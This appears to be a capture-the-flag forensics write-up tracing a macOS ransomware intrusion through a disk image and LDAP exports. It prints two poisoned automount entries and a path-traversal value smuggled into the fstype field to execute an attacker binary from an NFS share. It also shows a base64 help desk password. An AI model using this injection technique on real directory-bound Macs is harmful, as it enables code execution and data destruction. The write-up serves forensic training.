## Rosetta I

### The setup

Haldenbrook runs one LDAP server for two jobs. It's the directory, holding the accounts, groups, and automount maps, and it's also the NFS file server for everyone's home directory. One box, `192.168.72.2`, both roles.

The office Macs are bound to it. When Jonathan logs in and something reads `/home/j.whitfield`, his Mac doesn't open a local folder. It queries the directory for that path, gets back an NFS location, and mounts it. autofs does the mounting, following a map called `auto_home`.

Anyone who can write to `auto_home` controls what happens whenever a bound Mac touches a path under `/home`.

We get two pieces of evidence: a forensic image of Jonathan's Mac (the E01), and three LDIF exports from the directory server.

- `haldenbrook-full.ldif`, the complete dump: people, groups, and every automount entry
- `haldenbrook-directory.ldif`, just the people and groups
- `haldenbrook-autohome.ldif`, only the `auto_home` map

LDIF is plain text. Each entry has a `dn` (its distinguished name), its attributes, and four audit fields LDAP maintains by itself: `creatorsName` and `createTimestamp` for who made it and when, `modifiersName` and `modifyTimestamp` for the last change.

### Reading the image

The E01 is an APFS volume from a Sequoia machine. You could boot it in a VM on Apple Silicon, but there's no reason to. We only need to read files, and `dissect` does that from any OS. One can write a script to get a shell into the image at the root of Data volume

`ls`, `cd`, `cat`, and `xxd` do what they say, and `extract` pulls a file onto your own disk.

Jonathan's account is under `Users`. (`/home` is the autofs mount point, not a real local path.)

```
/$ ls
  d          0  .DocumentRevisions-V100
  d          0  .Spotlight-V100
  d          0  .TemporaryItems
  d          0  .fseventsd
  d          0  Applications
  d          0  Library
  d          0  MobileSoftwareUpdate
  d          0  System
  d          0  Users
  d          0  Volumes
  d          0  cores
  d          0  home
  d          0  mnt
  d          0  opt
  d          0  private
  d          0  shared
  d          0  sw
  d          0  usr
/$ cd Users
/Users$ ls
  f          0  .localized
  d          0  Shared
  d          0  j.whitfield
/Users$ cd j.whitfield
/Users/j.whitfield$ ls
  d          0  .Trash
  d          0  .ssh
  f        789  .zsh_history
  d          0  .zsh_sessions
  d          0  Desktop
  d          0  Documents
  d          0  Downloads
  d          0  Library
  d          0  Movies
  d          0  Music
  d          0  Pictures
  d          0  Public
  f        320  helper_cache_0000.bin
  f        176  helper_cache_0001.bin
  f        176  helper_cache_0002.bin
  f        176  helper_cache_0003.bin
  f       1968  helper_cache_0004.bin
  f        720  helper_cache_0005.bin
  f         16  helper_cache_0006.bin
  f       1040  helper_cache_0007.bin
  f      16400  helper_cache_0008.bin
  f      16400  helper_cache_0009.bin
  f      36880  helper_cache_000a.bin
  f       4112  helper_cache_000b.bin
  f      16400  helper_cache_000c.bin
  f         64  helper_cache_000d.bin
  f         64  helper_cache_000e.bin
  f      16400  helper_cache_000f.bin
  f         64  helper_cache_0010.bin
  f       4112  helper_cache_0011.bin
  f         16  helper_cache_0012.bin
  f      16384  helper_cache_0013.bin
  f         64  helper_cache_0014.bin
  f      16400  helper_cache_0015.bin
  f       1104  helper_cache_0016.bin
  f       4112  helper_cache_0017.bin
  f         64  helper_cache_0018.bin
  f         16  helper_cache_0019.bin
  f       8208  helper_cache_001a.bin
  f         64  helper_cache_001b.bin
  f      32784  helper_cache_001c.bin
  
```

And lots of other encrypted files of the same type.

The documents are all there, but each one is now a `helper_cache_*.bin` blob: encrypted data where a real file used to be. Nothing is missing, as the report assumed. It was encrypted and renamed.

Something also set up persistence. The per-user LaunchAgents:

```
/Users/j.whitfield$ ls Library/LaunchAgents
  f        412  com.apple.diagnosticd.plist
  f        437  com.apple.mdworker.plist
  f        448  com.apple.systemupdate.plist
/Users/j.whitfield$ 
```

One plist is posing as an Apple background job: the foothold, reinstalling on every login.

### The Mac trusts the directory

Jonathan didn't do anything risky. No download, no pasted script. The entry point was the thing the Mac trusts automatically: its network home directories.

autofs keeps its master config at `/etc/auto_master`:

```
/Users/j.whitfield$ cat /private/etc/auto_master
#
# Automounter master map
#
+auto_master		# Use directory service
#/net			-hosts		-nobrowse,hidefromfinder,nosuid
/Network/Servers	-fstab
/-			-static

/Users/j.whitfield$ 
```

`/home` maps to `auto_home`, and `auto_home` isn't stored locally. It's served from LDAP. So every path under `/home` resolves to whatever the directory returns, and those returns are the LDIF in the handout.

### The exports

Start with `haldenbrook-directory.ldif`. The people are simpler to read than the mounts.

Fifteen employees, identical in structure. UIDs from 10001 up, each in a department group (`it`, `finance`, `engineering`, `sales`, gids 2001 through 2004), every record stamped `20260415120100Z` and created by `cn=admin`. Uniform and unremarkable.

m.ortiz is neither.

```
dn: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
uid: m.ortiz
cn: Maria Ortiz
uidNumber: 1101
gidNumber: 1000
objectClass: shadowAccount
userPassword:: SGVscERlc2syMDI2IQ==
description: IT Help Desk - Level 2
```

Nothing about it lines up. UID 1101 and GID 1000 instead of the 10000/2000 range everyone else uses. A `shadowAccount` objectClass no one else carries. And a `userPassword`, which none of the fifteen real staff have, sitting in the dump in base64:

```
pineapple@pineapple ~ % echo "SGVscERlc2syMDI2IQ==" | base64 -d
HelpDesk2026!% 
```

A help desk account with its password published in the directory. A help desk login draws no attention when it touches user-facing config, which is exactly what it gets used for here.

The mounts are in `haldenbrook-autohome.ldif`. Seventeen entries, and fifteen are identical:

```
automountKey: c.blake
automountInformation: -fstype=nfs,rw,soft,intr 192.168.72.2:/export/home/c.blake
creatorsName: cn=admin,dc=haldenbrook,dc=internal
createTimestamp: 20260415120300Z
```

Same options, same server, same creator, same April date, fifteen times. `fstype=nfs`, each home mounted off `192.168.72.2`, all created by admin when the directory was set up.

Two entries are different.

First:

```
dn: automountKey=k.novak,automountMapName=auto_home,dc=haldenbrook,dc=internal
automountKey: k.novak
automountInformation: -fstype=nfs,dev,rw,soft,intr 192.168.72.100:/export/c8x
creatorsName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
createTimestamp: 20261127083000Z
modifiersName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
modifyTimestamp: 20261127083000Z
```

Second:

```
dn: automountKey=s.pierce,automountMapName=auto_home,dc=haldenbrook,dc=internal
automountKey: s.pierce
automountInformation: -fstype=nfs/../../../home/k.novak/p,rw,soft,intr 192.168.72.100:/tmp
creatorsName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
createTimestamp: 20261127083000Z
modifiersName: uid=m.ortiz,ou=People,dc=haldenbrook,dc=internal
modifyTimestamp: 20261127083000Z
```

Against the fifteen legitimate entries, the differences are immediate.

Creator: both are `uid=m.ortiz`, not `cn=admin`, the help desk account from the password we just decoded. Date: `20261127083000Z`, 27 November, over seven months after the April setup. Server: `192.168.72.100`, not the real file server at `192.168.72.2`. And the keys, k.novak and s.pierce, match no account in People. They're shaped like usernames, initial plus surname, so they read as normal in a long map, but neither is a real person at Haldenbrook.

k.novak also sets a mount option the others don't: `dev`, which lets device nodes on the share be treated as real devices. That matters later.

The full export confirms the hierarchy. `auto_master` routes `/home` to `auto_home`, so any access under `/home` runs through this map, s.pierce included.

### What s.pierce actually does

On a normal entry the fstype is `nfs`. On s.pierce it's:

```
nfs/../../../home/k.novak/p
```

That's not a filesystem type. It's a path.

`automountd` picks its helper by prepending `/sbin/mount_` to the fstype. For `nfs` that's `/sbin/mount_nfs`, the real helper. For the poisoned value it builds:

```
/sbin/mount_nfs/../../../home/k.novak/p
```

which resolves to:

```
/home/k.novak/p
```

So `automountd` runs a file named `p` at `/home/k.novak` instead of a mount helper. And `/home/k.novak` is the other poisoned entry, pointing at the attacker's share `192.168.72.100:/export/c8x` with `dev` set. The attacker's binary sits on that share, the traversal runs it, and it runs with the automount daemon's privileges.

This is **CVE-2026-84568**, a path traversal in autofs fstype handling that turns a writable automount map into arbitrary code execution. Apple fixed it in macOS Sequoia 15.8.

The two entries split the work:

- **k.novak** is delivery. It mounts the attacker's NFS share at `/home/k.novak`, and `dev` lets the dropped payload sit there as an executable.
- **s.pierce** is the trigger. The traversal in its fstype reaches into k.novak's mount and runs `p`.

Accessing `/home/s.pierce` on a bound Mac fires the chain. That accounts for the encrypted files and the LaunchAgent already found in Jonathan's home.

### The flag

Everything the flag needs is in those two entries and the account behind them.

Account used to make the unauthorized changes: `m.ortiz`. Both poisoned entries carry `creatorsName: uid=m.ortiz`, and the password `HelpDesk2026!` was sitting in the directory.

Automount entry used for execution: `s.pierce`. k.novak stages the payload; the traversal in s.pierce's fstype runs it.

CVE exploited: `CVE-2026-84568`, the autofs fstype path traversal.

Timestamp of the malicious entries: `20261127083000Z`, 27 November 2026 at 08:30:00 UTC, seven months after the real setup date.

Path traversal payload: `nfs/../../../home/k.novak/p`, the fstype that escapes `/sbin/` and lands on the attacker's binary.

```
nite{m.ortiz_s.pierce_CVE-2026-84568_20261127083000Z_nfs/../../../home/k.novak/p}
```
